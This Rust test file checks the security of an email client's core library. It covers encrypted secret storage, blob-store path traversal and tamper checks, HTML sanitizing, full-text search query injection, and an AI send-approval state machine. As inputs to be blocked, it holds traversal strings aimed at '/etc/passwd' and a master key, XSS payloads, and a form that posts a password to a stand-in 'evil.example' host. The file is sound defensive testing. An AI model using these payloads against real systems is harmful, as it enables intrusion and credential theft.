use rustmail_core::blob::BlobStore;
use rustmail_core::db::MailDb;
use rustmail_core::error::CoreError;
use rustmail_core::html::sanitize_email_html;
use rustmail_core::model::{AiApprovalStatus, AiSettings, ComposeDraft, PendingAiApproval};
use rustmail_core::tokenizer::build_fts_query;
use rustmail_core::vault::MasterKey;
use rustmail_tracking::TrackerConfig;

#[test]
fn encrypted_settings_hide_secrets_at_rest_and_reject_wrong_key() {
    let dir = std::env::temp_dir().join(format!("rustmail-sec-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let db_path = dir.join("sec.db");
    let db = MailDb::open(&db_path).unwrap();
    let key = MasterKey::from_bytes([0x5Au8; 32]);
    let wrong_key = MasterKey::from_bytes([0xA5u8; 32]);

    let tcfg = TrackerConfig {
        enabled: true,
        base_url: "https://track.example.com".into(),
        api_token: "TOP_SECRET_TRACKER_TOKEN".into(),
        signing_secret: "TOP_SECRET_HMAC_KEY".into(),
        self_open_grace_secs: 12,
    };
    db.save_tracker_config_secure(&tcfg, Some(&key)).unwrap();

    let acfg = AiSettings {
        mcp_http_enabled: true,
        mcp_bind_addr: "127.0.0.1:8787".into(),
        mcp_bearer_token: "TOP_SECRET_MCP_TOKEN".into(),
        llm_base_url: "https://llm.example/v1".into(),
        llm_model: "gpt-4o-mini".into(),
        llm_api_key: "sk-TOP_SECRET_LLM_KEY".into(),
    };
    db.save_ai_settings_secure(&acfg, Some(&key)).unwrap();

    // Verify raw SQLite rows contain encrypted envelopes and zero plaintext secrets.
    let conn = rusqlite::Connection::open(&db_path).unwrap();
    for (setting_key, forbidden) in [
        ("tracker_config", "TOP_SECRET_TRACKER_TOKEN"),
        ("tracker_config", "TOP_SECRET_HMAC_KEY"),
        ("ai_settings", "TOP_SECRET_MCP_TOKEN"),
        ("ai_settings", "sk-TOP_SECRET_LLM_KEY"),
    ] {
        let raw: String = conn
            .query_row(
                "SELECT value FROM app_settings WHERE key = ?1",
                [setting_key],
                |r| r.get(0),
            )
            .unwrap();
        assert!(raw.starts_with("vault:v1:"));
        assert!(!raw.contains(forbidden));
    }

    assert_eq!(db.load_tracker_config_secure(Some(&key)).unwrap(), tcfg);
    assert_eq!(db.load_ai_settings_secure(Some(&key)).unwrap(), acfg);
    assert!(db.load_tracker_config_secure(Some(&wrong_key)).is_err());
    assert!(db.load_ai_settings_secure(Some(&wrong_key)).is_err());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn blob_store_blocks_traversal_and_bitflip_tampering() {
    let dir = std::env::temp_dir().join(format!("rustmail-blob-sec-{}", uuid::Uuid::new_v4()));
    let store = BlobStore::new(&dir).unwrap();
    let hash = store.put(b"sensitive attachment bytes").unwrap();

    for bad in [
        "../etc/passwd",
        "../../master.key",
        "abc\0def",
        "0000",
        "ZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZZ",
    ] {
        assert!(matches!(store.get(bad), Err(CoreError::InvalidInput(_))));
    }

    let blob_path = dir.join(&hash[..2]).join(format!("{hash}.zst"));
    let mut bytes = std::fs::read(&blob_path).unwrap();
    let last = bytes.len() - 1;
    bytes[last] ^= 0xFF;
    std::fs::write(&blob_path, bytes).unwrap();
    assert!(store.get(&hash).is_err());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn html_sanitizer_blocks_xss_and_emits_strict_csp() {
    let hostile = r#"<html><body>
<script>alert('xss')</script>
<iframe src="javascript:alert(1)"></iframe>
<form action="https://evil.example/steal"><input name="pw"/></form>
<img src="https://tracker.evil/pixel.gif" onerror="alert(2)" alt="pic"/>
<a href="javascript:alert(3)" onclick="alert(4)">Click</a>
<p>Safe text</p>
</body></html>"#;
    let sanitized = sanitize_email_html(hostile, false);
    assert_eq!(sanitized.blocked_remote_images, 1);
    assert!(sanitized.sandbox_document.contains("script-src 'none'"));
    assert!(!sanitized.sandbox_document.contains("<script"));
    assert!(!sanitized.sandbox_document.contains("<iframe"));
    assert!(!sanitized.sandbox_document.contains("<form"));
    assert!(!sanitized.sandbox_document.contains("onerror="));
    assert!(!sanitized.sandbox_document.contains("onclick="));
    assert!(!sanitized.sandbox_document.contains("javascript:"));
    assert!(sanitized.sandbox_document.contains("Safe text"));
}

#[test]
fn fts_query_builder_neutralizes_injection_syntax() {
    let mut db = MailDb::open_in_memory().unwrap();
    db.seed_demo_data().unwrap();
    for hostile in [
        r#"" OR 1=1 --"#,
        "NEAR/3 *",
        "\"unbalanced",
        "^prefix* -exclude",
        "报价：（测试）【*】\"\"",
    ] {
        let _q = build_fts_query(hostile);
        assert!(db.search_messages(hostile, None).is_ok());
    }
}

#[test]
fn ai_approval_state_machine_prevents_replay_and_skip() {
    let db = MailDb::open_in_memory().unwrap();
    db.create_ai_approval(&PendingAiApproval {
        id: "sec-appr-1".into(),
        client_name: "UntrustedAgent".into(),
        account_id: Some("acc-1".into()),
        draft: ComposeDraft::default(),
        reason: None,
        status: AiApprovalStatus::Pending,
        created_at: 1,
        resolved_at: None,
    })
    .unwrap();
    assert!(
        !db.resolve_ai_approval("sec-appr-1", AiApprovalStatus::Sent, 2)
            .unwrap()
    );
    assert!(
        db.resolve_ai_approval("sec-appr-1", AiApprovalStatus::Rejected, 3)
            .unwrap()
    );
    assert!(
        !db.resolve_ai_approval("sec-appr-1", AiApprovalStatus::Approved, 4)
            .unwrap()
    );
}
